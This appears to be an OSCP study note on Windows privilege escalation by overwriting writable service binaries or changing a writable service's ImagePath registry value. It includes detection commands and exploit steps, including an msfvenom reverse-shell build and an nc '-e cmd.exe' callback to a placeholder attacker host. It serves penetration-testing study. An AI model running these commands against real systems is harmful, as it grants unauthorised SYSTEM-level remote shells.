---
tags: [oscp, privesc, windows, services, registry]
aliases: [Weak Service Binary Permissions, Weak Registry Permissions, ImagePath]
---

# :LiArchive: Weak Service Binary & Registry Permissions

Back to [[00 - Service Misconfigs Index]]

Two closely-related misconfigs:
- **A)** The service's **executable file** is writable → overwrite it.
- **B)** The service's **registry key** is writable → change `ImagePath`.

Either way the service account (usually SYSTEM) runs your code on restart.

---

## A) Writable service binary

### :LiSearch: Detect
```cmd
:: get the binary path
sc qc <service>

:: check perms on it
accesschk.exe /accepteula -quvw "C:\Path\service.exe"

icacls "C:\Path\service.exe"
```
Writable by you/`Users`/`Everyone`/`Authenticated Users` → exploitable.

PowerUp: `Get-ModifiableServiceFile`.

### :LiListOrdered: Exploit
```cmd
:: 1. back up original
copy "C:\Path\service.exe" "C:\Windows\Temp\service.exe.bak"

:: 2. replace with payload (match arch; keep same filename)
copy /y C:\Windows\Temp\evil.exe "C:\Path\service.exe"

:: 3. restart
sc stop <service> & sc start <service>
```
Build `evil.exe`:
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f exe -o evil.exe
```

### :LiTriangleAlert: Errors
> [!bug] `Access is denied` copying over the exe
> The file is locked because the service is **running**. Stop it first (`sc stop`), or if it can't be stopped, you can't overwrite a running binary — pivot to method B or [[Weak Service Permissions]].

> [!bug] Overwrote it, service won't start
> Your payload exe isn't a service binary → `1053`, but it still executed on start attempt. If you need the service healthy later, restore the `.bak`.

---

## B) Writable service registry key

Even without file/`sc config` rights, write access to the service's registry key lets you change `ImagePath` (the binary it launches).

### :LiSearch: Detect
```cmd
accesschk.exe /accepteula -kvuqsw "HKLM\System\CurrentControlSet\Services\<service>"

accesschk.exe /accepteula -kvuqsw "HKLM\System\CurrentControlSet\Services"
```
Look for `KEY_WRITE` / `KEY_ALL_ACCESS` for your user/group.

PowerShell:
```powershell
Get-Acl HKLM:\System\CurrentControlSet\Services\<service> | Format-List
```

### :LiListOrdered: Exploit
```cmd
reg add "HKLM\System\CurrentControlSet\Services\<service>" /v ImagePath /t REG_EXPAND_SZ /d "C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe" /f

sc stop <service> & sc start <service>
```
Or point `ImagePath` at a dropped `evil.exe`.

### :LiTriangleAlert: Errors
> [!bug] `ERROR: Access is denied` on reg add
> You don't have write on that specific value/key. Re-check accesschk; you may only have write on a **different** service's key.

> [!bug] Changed ImagePath, nothing happens
> Service may cache config. Force restart; if it's auto-start and unstoppable, trigger a reboot. Confirm `sc qc <service>` now shows your new path.

---

## :LiRepeat: Also check: writable PATH directory used by a service
If a service launches a binary by name (no full path) and a writable dir sits early in the system `PATH`, drop a trojan there. Overlaps with [[DLL Hijacking]] and PATH abuse.
```cmd
accesschk.exe /accepteula -dqv "C:\some\writable\pathdir"

echo %PATH%
```

## :LiRefreshCw: Alternatives
[[Weak Service Permissions]] · [[Unquoted Service Path]] · [[AlwaysInstallElevated]] · [[DLL Hijacking]]

## :LiLibrary: References
- accesschk: `https://learn.microsoft.com/sysinternals/downloads/accesschk`
- PowerUp functions: `https://github.com/PowerShellMafia/PowerSploit`
